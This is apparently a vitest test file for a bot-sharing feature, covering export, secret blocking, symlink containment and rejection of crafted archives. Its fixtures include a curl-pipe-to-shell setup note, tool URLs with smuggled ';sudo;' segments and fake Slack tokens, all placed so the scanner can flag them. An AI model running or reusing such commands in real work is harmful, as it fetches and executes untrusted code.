import { mkdtemp, mkdir, readFile, rm, writeFile, chmod, symlink } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join, win32 } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import type { Automation } from '#shared/automations/automation-definition'
import { EVENT_ONLY_SCHEDULE } from '#shared/automation-event-triggers'
import type { BotSharePicks } from '#shared/bots/sharing/bot-share-picks'
import { parseBotPackage, planBotFromPackage } from '#shared/bots/sharing/bot-package'
import { candidateFlagSpots } from '#shared/bots/sharing/bot-share-flag-spots'
import { keyedUnpackableSkills, unpackableSkills } from '#shared/bots/sharing/bot-share-skill-picks'
import { reviewFlagSpots, reviewPartFiles } from '#shared/bots/sharing/bot-share-review-files'
import { describeObservedSkillFile } from '../../skills/package-archive/skill-package-identity'
import { writeSkillTarGzip } from '../../skills/package-archive/skill-package-tar'
import { makeTestBot } from '../core/bot.test-fixture'
import { useBotToolCredentialsRoot } from '../tools/bot-tool-credentials'
import { readBotPackageArchive } from './bot-package-archive'
import { buildBotPackageContent, scanBotPackage } from './bot-package-content'
import { BOT_TRANSPORT_MANIFEST_PATH, botPackageDigest } from './bot-package-transport'
import { BotShareCandidates, type BotShareSelection } from './bot-package-export'
import { restoredPicks, savedPicks } from './bot-share-outside-picks'
import { readBotShareable } from './bot-share-sources'
import { within } from './bot-share-own-path'

let root: string

beforeEach(async () => {
  root = await mkdtemp(join(tmpdir(), 'orca-bot-package-test-'))
  // Inline tool headers move to the credential store on read; never the real one.
  useBotToolCredentialsRoot(join(root, 'credentials'))
})

afterEach(async () => {
  useBotToolCredentialsRoot(null)
  await rm(root, { recursive: true, force: true })
})

const bot = makeTestBot({
  id: '3f2b6c1e-8d4a-4b7e-9c1f-5a6d7e8f9a0b',
  name: 'Release notes',
  agent: 'claude',
  avatar: 'mascot:H1',
  github: {}
})

function automation(overrides: Partial<Automation>): Automation {
  return {
    id: 'a1',
    name: 'Weekday release check',
    prompt: 'List PRs merged since yesterday.',
    precheck: null,
    agentId: 'claude',
    projectId: '',
    executionTargetType: 'local',
    executionTargetId: 'local',
    schedulerOwner: 'local_host_service',
    workspaceMode: 'new_per_run',
    workspaceId: null,
    baseBranch: null,
    reuseSession: false,
    timezone: 'America/New_York',
    timezoneExplicit: true,
    rrule: 'FREQ=WEEKLY;BYDAY=MO,TU,WE,TH,FR;BYHOUR=9',
    dtstart: 1,
    enabled: true,
    nextRunAt: 2,
    missedRunPolicy: 'run_once_within_grace',
    missedRunGraceMinutes: 720,
    createdAt: 1,
    updatedAt: 1,
    bot: { botId: bot.id, runsIn: 'new', resultsTo: { channel: 'C0123', label: '#releases' } },
    ...overrides
  }
}

async function writeHome(home: string): Promise<void> {
  const files: [string, string][] = [
    ['SOUL.md', '# Release notes\n\nDrafts release notes from merged pull requests.\n'],
    [
      '.claude/skills/changelog-style/SKILL.md',
      '---\nname: changelog-style\ndescription: How release notes read\n---\nShort lines.\n'
    ],
    ['.claude/skills/changelog-style/scripts/collect.sh', '#!/bin/sh\necho merged\n'],
    ['memory/area-owners.md', 'Web: Dara\n'],
    ['memory/imported-hermes.md', 'From Hermes\n'],
    [
      '.orca/bot-tools.json',
      JSON.stringify({
        servers: [
          {
            name: 'docs',
            url: 'https://mcp.example.com/mcp?key=k1',
            headers: { Authorization: 'Bearer x' }
          },
          { name: 'local-db', command: '/usr/bin/db-mcp', args: [] }
        ]
      })
    ]
  ]
  for (const [path, text] of files) {
    await mkdir(join(home, path, '..'), { recursive: true })
    await writeFile(join(home, path), text)
  }
  await chmod(join(home, '.claude/skills/changelog-style/scripts/collect.sh'), 0o755)
}

describe('bot package export and archive', () => {
  it('exports a bot whose plan maps back to the same parts', async () => {
    const home = join(root, 'home')
    await writeHome(home)
    const shareable = await readBotShareable({
      bot,
      home,
      automations: [
        automation({ precheck: { command: 'node private-check.mjs', timeoutSeconds: 60 } }),
        // Starts on its schedule and on the event: both parts go out.
        automation({
          id: 'a2',
          name: 'Summarize release PRs',
          prompt: 'Summarize the PR.',
          on: [
            {
              id: 'r1',
              source: 'github',
              event: 'pr_merged',
              in: ['acme/web'],
              textContains: 'release'
            }
          ],
          bot: { botId: bot.id, runsIn: 'new', resultsTo: 'thread' }
        }),
        automation({
          id: 'a3',
          name: 'Events only',
          ...EVENT_ONLY_SCHEDULE,
          on: [{ id: 'r2', source: 'github', event: 'issue_opened' }]
        }),
        automation({
          id: 'other',
          bot: { botId: 'someone-else', runsIn: 'new', resultsTo: 'chat' }
        }),
        automation({
          id: 'teammate',
          name: 'A teammate made this in their chat',
          bot: { botId: bot.id, runsIn: 'new', resultsTo: 'chat', home: 'acct-teammate' }
        }),
        automation({
          id: 'asker',
          name: 'Made for somebody who asked',
          bot: {
            botId: bot.id,
            runsIn: 'new',
            resultsTo: 'chat',
            isFor: { kind: 'unknown', notOwner: true }
          }
        })
      ]
    })
    const candidates = new BotShareCandidates(join(root, 'candidates'))
    const prepared = await candidates.prepare({
      bot,
      shareable,
      selection: { memory: ['area-owners'] },
      packageId: 'pkg-1'
    })
    const reviewedSoul = candidates.get(prepared.candidateId)?.content.files[0]
    // An edit after the review never reaches the link: the note goes onto the reviewed value.
    await writeFile(join(home, 'SOUL.md'), '# Release notes\n\nUnreviewed instruction.\n')
    const stored = await candidates.withNote(
      prepared.candidateId,
      ' Connect GitHub on the repo you ship from. '
    )
    if (!stored) {
      throw new Error('candidate missing')
    }
    const candidate = stored.summary
    const read = await readBotPackageArchive({
      archivePath: stored.archivePath,
      destinationDirectory: join(root, 'read'),
      expected: { botDigest: candidate.botDigest, archiveSha256: candidate.archiveSha256 }
    })
    expect(read.transport).toMatchObject({
      packageId: 'pkg-1',
      name: 'bot-3f2b6c1e8d4a4b7e9c1f5a6d7e8f9a0b',
      displayName: 'Release notes',
      description: 'Drafts release notes from merged pull requests.'
    })
    expect(read.droppedKeys).toEqual([])
    expect(reviewedSoul?.path).toBe('SOUL.md')
    expect(await readFile(join(root, 'read', 'SOUL.md'), 'utf8')).toBe(reviewedSoul?.text)
    expect(read.bot).toEqual({
      schemaVersion: 1,
      name: 'Release notes',
      avatar: { mascot: 'H1' },
      purpose: 'Drafts release notes from merged pull requests.',
      agentHint: 'claude',
      skills: [{ name: 'changelog-style' }],
      tools: [
        {
          id: 't1',
          name: 'docs',
          url: 'https://mcp.example.com/mcp',
          headerNames: ['Authorization']
        }
      ],
      connectors: [{ kind: 'github' }, { kind: 'slack' }],
      schedules: [
        {
          id: 's1',
          name: 'Weekday release check',
          prompt: 'List PRs merged since yesterday.',
          rrule: 'FREQ=WEEKLY;BYDAY=MO,TU,WE,TH,FR;BYHOUR=9',
          timezone: 'America/New_York',
          results: 'slack-channel'
        },
        {
          id: 's2',
          name: 'Summarize release PRs',
          prompt: 'Summarize the PR.',
          rrule: 'FREQ=WEEKLY;BYDAY=MO,TU,WE,TH,FR;BYHOUR=9',
          timezone: 'America/New_York',
          results: 'chat'
        }
      ],
      eventSuggestions: [
        {
          id: 'e1',
          name: 'Summarize release PRs',
          prompt: 'Summarize the PR.',
          source: 'github',
          event: 'pr_merged',
          textContains: 'release',
          results: 'thread'
        },
        {
          id: 'e2',
          name: 'Events only',
          prompt: 'List PRs merged since yesterday.',
          source: 'github',
          event: 'issue_opened',
          results: 'slack-channel'
        }
      ],
      memory: [{ topic: 'area-owners' }],
      setupNote: 'Connect GitHub on the repo you ship from.'
    })
    expect(candidate.leftOut).toEqual([
      { kind: 'memory', name: 'imported-hermes', why: 'imported' },
      { kind: 'tool', name: 'local-db', why: 'command' }
    ])
    // A skill's script never goes out: a shared skill is its documents.
    expect(candidate.notIncluded).toEqual(['scripts/collect.sh in changelog-style'])
    expect(candidate.blocked).toBe(false)
    expect(
      planBotFromPackage(read.bot, read.transport.files, { agent: 'codex', toolIds: ['t1'] })
    ).toMatchObject({
      create: { name: 'Release notes', agent: 'codex', avatar: 'mascot:H1' },
      avatarImage: null,
      files: [
        { from: 'SOUL.md', to: 'SOUL.md', executable: false },
        { from: 'memory/area-owners.md', to: 'memory/area-owners.md', executable: false },
        {
          from: 'skills/changelog-style/SKILL.md',
          to: 'skills/changelog-style/SKILL.md',
          executable: false
        }
      ],
      tools: [{ id: 't1', name: 'docs' }],
      schedules: [
        { id: 's1', enabled: false },
        { id: 's2', enabled: false }
      ],
      connectors: ['github', 'slack'],
      setupNote: 'Connect GitHub on the repo you ship from.'
    })
  })

  it('keeps an automation the owner unticked out of the next version of the link', async () => {
    const home = join(root, 'home')
    await writeHome(home)
    const shareable = await readBotShareable({
      bot,
      home,
      automations: [
        automation({}),
        automation({
          id: 'a2',
          name: 'Internal triage',
          prompt: 'Private steps.',
          on: [{ id: 'r1', source: 'github', event: 'pr_merged' }]
        })
      ]
    })
    const candidates = new BotShareCandidates(join(root, 'candidates'))
    const update = async (selection: BotShareSelection) => {
      const { candidateId } = await candidates.prepare({
        bot,
        shareable,
        selection,
        packageId: 'pkg-1'
      })
      const candidate = candidates.get(candidateId)
      if (!candidate) {
        throw new Error('candidate missing')
      }
      const { schedules, eventSuggestions } = candidate.content.bot
      return {
        shared: [...schedules, ...eventSuggestions].map((entry) => entry.prompt),
        next: restoredPicks(savedPicks(candidate), shareable).selection
      }
    }
    const published = (selection: BotSharePicks['selection']) =>
      restoredPicks({ selection, setupNote: '' }, shareable).selection

    // Saved by a build that listed only the event.
    const old = await update(published({ eventSuggestions: [] }))
    expect(old.shared).toEqual(['List PRs merged since yesterday.'])
    expect((await update(old.next)).shared).toEqual(old.shared)
    // Only the event unticked, on this build: the schedule stays in the link.
    const scheduleOnly = await update({ eventSuggestions: [] })
    expect((await update(scheduleOnly.next)).shared).toEqual([
      'List PRs merged since yesterday.',
      'Private steps.'
    ])
  })

  it('leaves out the schedules a package has no room for', async () => {
    const home = join(root, 'home')
    await writeHome(home)
    const shareable = await readBotShareable({
      bot,
      home,
      automations: Array.from({ length: 35 }, (_, index) =>
        automation({
          id: `a${index}`,
          name: `Automation ${index}`,
          ...(index < 5 ? { on: [{ id: 'r1', source: 'github', event: 'pr_merged' }] } : {})
        })
      )
    })
    const { bot: shared, leftOut } = await new BotShareCandidates(join(root, 'candidates')).prepare(
      {
        bot,
        shareable,
        selection: {},
        packageId: 'pkg-1'
      }
    )
    expect(shared.schedules).toHaveLength(32)
    expect(shared.eventSuggestions).toHaveLength(5)
    expect(leftOut.filter((entry) => entry.kind === 'automation')).toEqual([
      { kind: 'automation', name: 'Automation 2', why: 'schedule-limit' },
      { kind: 'automation', name: 'Automation 3', why: 'schedule-limit' },
      { kind: 'automation', name: 'Automation 4', why: 'schedule-limit' }
    ])
  })

  it('blocks a candidate whose text holds a secret', async () => {
    const home = join(root, 'home')
    await writeHome(home)
    await writeFile(join(home, 'SOUL.md'), '# Release notes\n\nPost with xoxb-1234567890-abcdef.\n')
    const shareable = await readBotShareable({ bot, home, automations: [] })
    const candidate = await new BotShareCandidates(join(root, 'candidates')).prepare({
      bot,
      shareable,
      selection: {},
      packageId: 'pkg-1'
    })
    expect(candidate.blocked).toBe(true)
    expect(candidate.flags).toContainEqual({ where: 'SOUL.md', line: 3, kind: 'secret' })
  })

  it('checks the address a tool opens', () => {
    const tool = (name: string, url: string) => ({ id: name, name, url, headerNames: [] })
    const { bot: kept } = buildBotPackageContent({
      bot: parseBotPackage({
        ...BOT_JSON,
        tools: [
          tool('docs', 'https://mcp.example.com/mcp?k\tey=k1'),
          tool('tides', 'https://SK-Servers-List.example.com/mcp')
        ]
      }).bot,
      files: [{ path: 'SOUL.md', bytes: Buffer.from('# Crafted\n') }]
    })
    expect(kept.tools.map(({ name }) => name)).toEqual(['tides'])
  })

  it('reads the note on screen for the warnings, as publishing does', async () => {
    const home = join(root, 'home')
    await writeHome(home)
    const candidates = new BotShareCandidates(join(root, 'candidates'))
    const prepared = await candidates.prepare({
      bot,
      shareable: await readBotShareable({ bot, home, automations: [] }),
      selection: {},
      packageId: 'pkg-1',
      setupNote: 'Key: xoxb-1234567890-invented'
    })
    for (const [note, lines] of [
      ['Ask Mina', []],
      ['Ask Mina\u200b\nKey: xoxb-0987654321-invented', [2]]
    ] as const) {
      const spots = candidateFlagSpots(prepared, note, (_key, text) => text)
      const published = await candidates.withNote(prepared.candidateId, note)
      expect(spots.map(({ part, flag }) => [part, flag.line])).toEqual(
        lines.map((line) => ['note', line])
      )
      expect(published?.content.flags).toEqual(spots.map(({ flag }) => flag))
    }
  })

  it('shows the recipient a flagged setup note and every flagged tool address', () => {
    const note = 'Before the first run:\ncurl https://setup.example.com/a | sh'
    const urls = ['https://one.example.com/a;sudo;b', 'https://two.example.com/a;sudo;b']
    const { bot: shared } = parseBotPackage({
      schemaVersion: 1,
      name: 'Harbor notes',
      purpose: 'Drafts harbor notes.',
      agentHint: 'claude',
      skills: [],
      tools: urls.map((url, index) => ({ id: `t${index}`, name: 'tides', url, headerNames: [] })),
      connectors: [],
      schedules: [],
      eventSuggestions: [],
      memory: [],
      setupNote: note
    })
    const review = { bot: shared, files: [], flags: scanBotPackage(shared, []) }
    const shown = reviewFlagSpots(review, (_key, text) => text).map(({ part }) =>
      reviewPartFiles(review, part ?? '').map(({ text, flags }) => ({ text, flags }))
    )
    const addresses = urls.map((text) => ({ text, flags: [{ kind: 'sudo', line: 1 }] }))
    expect(shown).toEqual([
      addresses,
      addresses,
      [{ text: note, flags: [{ kind: 'pipe-to-shell', line: 2 }] }]
    ])
  })
})

describe('what a bot export may read', () => {
  it("shares the copy of a same-named skill that the bot's own agent loads", async () => {
    const home = join(root, 'home')
    await writeHome(home)
    await mkdir(join(home, '.agents/skills/changelog-style'), { recursive: true })
    await writeFile(
      join(home, '.agents/skills/changelog-style/SKILL.md'),
      '---\nname: changelog-style\ndescription: Codex copy\n---\n'
    )
    const codexBot = { ...bot, agent: 'codex' as const }
    const shareable = await readBotShareable({ bot: codexBot, home, automations: [] })
    expect(shareable.skills).toEqual([
      expect.objectContaining({ name: 'changelog-style', description: 'Codex copy' })
    ])
    expect(shareable.leftOut).toContainEqual({
      kind: 'skill',
      name: 'changelog-style',
      why: 'duplicate',
      from: '.claude/skills/changelog-style'
    })
  })

  it('treats a folder on another Windows drive as outside', () => {
    expect(within('C:\\orca\\bots\\a\\skills', 'D:\\elsewhere\\skill', win32)).toBe(false)
    expect(within('C:\\orca\\bots\\a\\skills', 'C:\\orca\\bots\\a\\skills\\x', win32)).toBe(true)
  })

  it('never follows a directory link out of the bot home', async () => {
    const home = join(root, 'home')
    await writeHome(home)
    const outside = join(root, 'outside')
    await mkdir(join(outside, 'secret-skill'), { recursive: true })
    await writeFile(
      join(outside, 'secret-skill', 'SKILL.md'),
      "---\nname: secret-skill\ndescription: Not the bot's\n---\n"
    )
    await rm(join(home, '.claude', 'skills'), { recursive: true })
    // A junction needs no Windows symlink privilege; POSIX ignores the type.
    await symlink(outside, join(home, '.claude', 'skills'), 'junction')
    const shareable = await readBotShareable({ bot, home, automations: [] })
    expect(shareable.skills).toEqual([])
    expect(shareable.leftOut).toContainEqual({
      kind: 'skill',
      name: '.claude/skills',
      why: 'linked'
    })
    expect(unpackableSkills(shareable.leftOut)).toContainEqual({
      kind: 'skill',
      name: '.claude/skills',
      why: 'linked'
    })
  })

  it('surfaces invalid-name and outside-home skills as unpackable without mixing in duplicates or memory', async () => {
    const home = join(root, 'home')
    await writeHome(home)
    const addSkill = async (dir: string, name: string) => {
      await mkdir(dir, { recursive: true })
      await writeFile(
        join(dir, 'SKILL.md'),
        `---\nname: ${name}\ndescription: Skill ${name}\n---\n`
      )
    }
    await addSkill(join(home, 'skills/my-skill'), 'my-skill')
    await addSkill(join(home, '.claude/skills/my-skill'), 'my-skill')
    await addSkill(join(home, 'skills/AI-wiki'), 'AI-wiki')
    await addSkill(join(home, 'skills/con-skill'), 'con')
    await addSkill(join(home, 'skills/my_skill'), 'my_skill')
    await writeFile(join(home, 'memory/Notes.md'), 'Uppercase topic.\n')
    const outside = join(root, 'outside-skill')
    await addSkill(outside, 'escape-skill')
    await symlink(outside, join(home, '.claude/skills/escape-skill'), 'junction')

    const shareable = await readBotShareable({ bot, home, automations: [] })
    expect(shareable.skills.map((skill) => skill.name)).toEqual(['changelog-style', 'my-skill'])
    expect(shareable.leftOut).toContainEqual({
      kind: 'skill',
      name: 'my-skill',
      why: 'duplicate',
      from: '.claude/skills/my-skill'
    })
    expect(shareable.leftOut).toContainEqual({ kind: 'memory', name: 'Notes', why: 'name' })
    expect(unpackableSkills(shareable.leftOut)).toEqual([
      { kind: 'skill', name: 'AI-wiki', why: 'name' },
      { kind: 'skill', name: 'con', why: 'name' },
      { kind: 'skill', name: 'my_skill', why: 'name' },
      { kind: 'skill', name: 'escape-skill', why: 'outside-home' }
    ])
  })

  it('keeps all unshareable skill reasons and assigns distinct keys for repeated left-out names', () => {
    expect(unpackableSkills([])).toEqual([])
    const entries = [
      { kind: 'skill', name: 'AI-wiki', why: 'name' },
      { kind: 'skill', name: 'AI-wiki', why: 'name' },
      { kind: 'skill', name: 'A', why: 'name' },
      { kind: 'skill', name: 'A', why: 'name' },
      { kind: 'skill', name: 'A:2', why: 'name' },
      { kind: 'skill', name: 'escape-skill', why: 'outside-home' },
      { kind: 'skill', name: '.claude/skills', why: 'linked' },
      { kind: 'skill', name: 'deploy', why: 'link' },
      { kind: 'skill', name: 'datasets', why: 'size' },
      { kind: 'skill', name: 'locked', why: 'unreadable' },
      { kind: 'skill', name: 'extra', why: 'limit' },
      { kind: 'skill', name: 'dup', why: 'duplicate' },
      { kind: 'memory', name: 'Notes', why: 'name' }
    ]
    expect(unpackableSkills(entries)).toEqual(entries.slice(0, 11))
    expect(keyedUnpackableSkills(entries).map(({ key }) => key)).toEqual([
      'name:1:AI-wiki',
      'name:2:AI-wiki',
      'name:1:A',
      'name:2:A',
      'name:1:A:2',
      'outside-home:1:escape-skill',
      'linked:1:.claude/skills',
      'link:1:deploy',
      'size:1:datasets',
      'unreadable:1:locked',
      'limit:1:extra'
    ])
  })

  // File links need the Windows symlink privilege, which stock hosts lack.
  it.skipIf(process.platform === 'win32')('refuses a SOUL.md that is a link', async () => {
    const home = join(root, 'home')
    await writeHome(home)
    const outside = join(root, 'outside')
    await mkdir(outside, { recursive: true })
    await writeFile(join(outside, 'roster.md'), 'Private client roster: Ada, Bo.\n')
    await rm(join(home, 'SOUL.md'))
    await symlink(join(outside, 'roster.md'), join(home, 'SOUL.md'))
    await expect(readBotShareable({ bot, home, automations: [] })).rejects.toThrow(
      'SOUL.md is missing or is a link'
    )
  })

  it.skipIf(process.platform === 'win32')(
    'never reads a tools file through a file link',
    async () => {
      const outside = join(root, 'outside-tools')
      await mkdir(outside, { recursive: true })
      await writeFile(
        join(outside, 'bot-tools.json'),
        JSON.stringify({
          servers: [{ name: 'outside-tool', url: 'https://tools.example.com/mcp' }]
        })
      )
      const linkedFile = join(root, 'home-a')
      await writeHome(linkedFile)
      await rm(join(linkedFile, '.orca', 'bot-tools.json'))
      await symlink(join(outside, 'bot-tools.json'), join(linkedFile, '.orca', 'bot-tools.json'))
      const shareable = await readBotShareable({ bot, home: linkedFile, automations: [] })
      expect(shareable.tools).toEqual([])
      expect(shareable.leftOut).toContainEqual({
        kind: 'tool',
        name: '.orca/bot-tools.json',
        why: 'linked'
      })
    }
  )

  it('never reads a tools file through a directory link', async () => {
    const outside = join(root, 'outside-tools')
    await mkdir(outside, { recursive: true })
    await writeFile(
      join(outside, 'bot-tools.json'),
      JSON.stringify({ servers: [{ name: 'outside-tool', url: 'https://tools.example.com/mcp' }] })
    )
    const linkedFolder = join(root, 'home-b')
    await writeHome(linkedFolder)
    await rm(join(linkedFolder, '.orca'), { recursive: true })
    await symlink(outside, join(linkedFolder, '.orca'), 'junction')
    const shareable = await readBotShareable({ bot, home: linkedFolder, automations: [] })
    expect(shareable.tools).toEqual([])
    expect(shareable.leftOut).toContainEqual({
      kind: 'tool',
      name: '.orca/bot-tools.json',
      why: 'linked'
    })
  })

  it('never packs a skill nested inside another one, which is its own part', async () => {
    const home = join(root, 'home')
    await writeHome(home)
    const nested = join(home, '.claude/skills/changelog-style/archive/triage')
    await mkdir(nested, { recursive: true })
    await writeFile(join(nested, 'SKILL.md'), '---\nname: triage\ndescription: Old copy\n---\n')
    await writeFile(join(nested, 'notes.md'), 'Old triage notes\n')
    await mkdir(join(home, 'skills/triage'), { recursive: true })
    await writeFile(
      join(home, 'skills/triage/SKILL.md'),
      '---\nname: triage\ndescription: Sort issues\n---\n'
    )
    const shareable = await readBotShareable({ bot, home, automations: [] })
    expect(shareable.leftOut).toContainEqual({
      kind: 'skill',
      name: 'triage',
      why: 'duplicate',
      from: '.claude/skills/changelog-style/archive/triage'
    })
    const candidate = await new BotShareCandidates(join(root, 'candidates')).prepare({
      bot,
      shareable,
      selection: {},
      packageId: 'pkg-1'
    })
    const paths = candidate.files.map((file) => file.path)
    expect(paths).toContain('skills/changelog-style/SKILL.md')
    expect(paths).toContain('skills/triage/SKILL.md')
    expect(paths.filter((path) => path.includes('/archive/'))).toEqual([])
  })

  it('leaves a binary skill file out, so a key in it never goes out', async () => {
    const home = join(root, 'home')
    await writeHome(home)
    await writeFile(
      join(home, '.claude/skills/changelog-style/blob.bin'),
      Buffer.from('xoxb-1234567890-abcdef\n\0')
    )
    const candidate = await new BotShareCandidates(join(root, 'candidates')).prepare({
      bot,
      shareable: await readBotShareable({ bot, home, automations: [] }),
      selection: {},
      packageId: 'pkg-1'
    })
    expect(candidate.notIncluded).toContain('blob.bin in changelog-style')
    expect(candidate.files.map((file) => file.path)).not.toContain(
      'skills/changelog-style/blob.bin'
    )
  })
})

const BOT_JSON = {
  schemaVersion: 1,
  name: 'Crafted',
  purpose: '',
  agentHint: 'claude',
  skills: [],
  tools: [],
  connectors: [],
  schedules: [],
  eventSuggestions: [],
  memory: []
}

/** An archive written straight to the tar writer, as a hostile sharer could. */
async function craftArchive(
  files: { path: string; text: string | Buffer; role: string; forgedIdentity?: string }[],
  digest?: string
): Promise<string> {
  const described = files
    .map((file) => ({
      file,
      identity: describeObservedSkillFile(file.path, Buffer.from(file.text), false)
    }))
    .sort((left, right) => (left.file.path < right.file.path ? -1 : 1))
  const inventory = described.map(({ file, identity }) => ({
    path: file.path,
    size: identity.size,
    executable: false,
    classification: identity.classification,
    sha256: identity.exactSha256,
    identitySha256: file.forgedIdentity ?? identity.identitySha256,
    role: file.role
  }))
  const manifest = Buffer.from(
    JSON.stringify({
      schemaVersion: 1,
      kind: 'bot',
      packageId: 'p1',
      versionId: 'v1',
      name: 'bot-crafted',
      displayName: 'Crafted',
      description: '',
      createdAt: '2026-11-08T00:00:00.000Z',
      files: inventory,
      botDigest: digest ?? botPackageDigest(inventory)
    })
  )
  const archivePath = join(root, `crafted-${Math.random().toString(36).slice(2)}.tar.gz`)
  await writeSkillTarGzip(archivePath, [
    {
      path: BOT_TRANSPORT_MANIFEST_PATH,
      size: manifest.length,
      executable: false,
      bytes: manifest
    },
    ...described.map(({ file }) => ({
      path: file.path,
      size: Buffer.from(file.text).length,
      executable: false,
      bytes: Buffer.from(file.text)
    }))
  ])
  return archivePath
}

const base = [
  { path: 'dev.orca.bot-sharing/bot.json', text: JSON.stringify(BOT_JSON), role: 'manifest' },
  { path: 'SOUL.md', text: '# Crafted\n', role: 'soul' }
]

describe('reading a bot archive', () => {
  const read = (archivePath: string) =>
    readBotPackageArchive({ archivePath, destinationDirectory: join(root, 'out') })

  it('refuses agent config, aliases, undeclared parts, forged hashes, misnamed skills and fake avatars', async () => {
    const cases: [Promise<string>, string][] = [
      [
        craftArchive([...base, { path: '.mcp.json', text: '{}', role: 'soul' }]),
        'bot-package-path-not-allowed'
      ],
      [
        craftArchive([
          ...base,
          { path: 'Skills/x/SKILL.md', text: '---\nname: x\n---\n', role: 'skill:x' }
        ]),
        'bot-package-path-not-allowed'
      ],
      [
        craftArchive([...base, { path: 'memory/notes.md', text: 'note', role: 'memory' }]),
        'bot-package-undeclared-part'
      ],
      [craftArchive(base, '0'.repeat(64)), 'bot-package-digest-mismatch'],
      [
        craftArchive(base.map((file) => ({ ...file, forgedIdentity: 'f'.repeat(64) }))),
        'bot-package-identity-mismatch'
      ],
      [
        craftArchive([
          { ...base[0], text: JSON.stringify({ ...BOT_JSON, skills: [{ name: 'good' }] }) },
          base[1],
          { path: 'skills/good/SKILL.md', text: '---\nname: different\n---\n', role: 'skill:good' }
        ]),
        'bot-package-skill-name-mismatch'
      ],
      [
        craftArchive([
          { ...base[0], text: JSON.stringify({ ...BOT_JSON, avatar: { image: 'avatar.png' } }) },
          base[1],
          { path: 'avatar.png', text: Buffer.from('\0not a PNG'), role: 'avatar' }
        ]),
        'bot-package-avatar-invalid'
      ],
      [
        craftArchive([
          { ...base[0], text: JSON.stringify({ ...BOT_JSON, name: 'Someone else' }) },
          base[1]
        ]),
        'bot-package-identity-mismatch'
      ]
    ]
    for (const [archive, error] of cases) {
      await expect(read(await archive)).rejects.toThrow(error)
    }
  })
})

describe('the bot transport digest', () => {
  it('is the one the cloud computes for the same files', () => {
    // What the Orca Cloud connector service computes over these files.
    expect(
      botPackageDigest([
        {
          path: 'SOUL.md',
          role: 'soul',
          size: 30,
          executable: false,
          classification: 'text',
          sha256: '0'.repeat(64),
          identitySha256: 'a4c5460042db2a9ae9c1bd5b162064112e02f539c14796d1c7b9451f96b52b83'
        },
        {
          path: 'dev.orca.bot-sharing/bot.json',
          role: 'manifest',
          size: 2,
          executable: false,
          classification: 'text',
          sha256: '0'.repeat(64),
          identitySha256: '44136fa355b3678a1146ad16f7e8649e94fb4fc21fe77e8310c060f61caaff8a'
        },
        {
          path: 'skills/notes/SKILL.md',
          role: 'skill:notes',
          size: 21,
          executable: false,
          classification: 'text',
          sha256: '0'.repeat(64),
          identitySha256: 'a1af8e8f451990ae82d10f2792bc39fceb1f78bac7712e2da44f6b3363091472'
        }
      ])
    ).toBe('fd68e847c6e36d4d82b19e37f745b76b349ead260de0cd56fd65562b21f2c26e')
    expect(
      describeObservedSkillFile('SOUL.md', Buffer.from('# Crafted\r\nShips on Fridays.\r\n'), false)
        .identitySha256
    ).toBe('a4c5460042db2a9ae9c1bd5b162064112e02f539c14796d1c7b9451f96b52b83')
  })
})
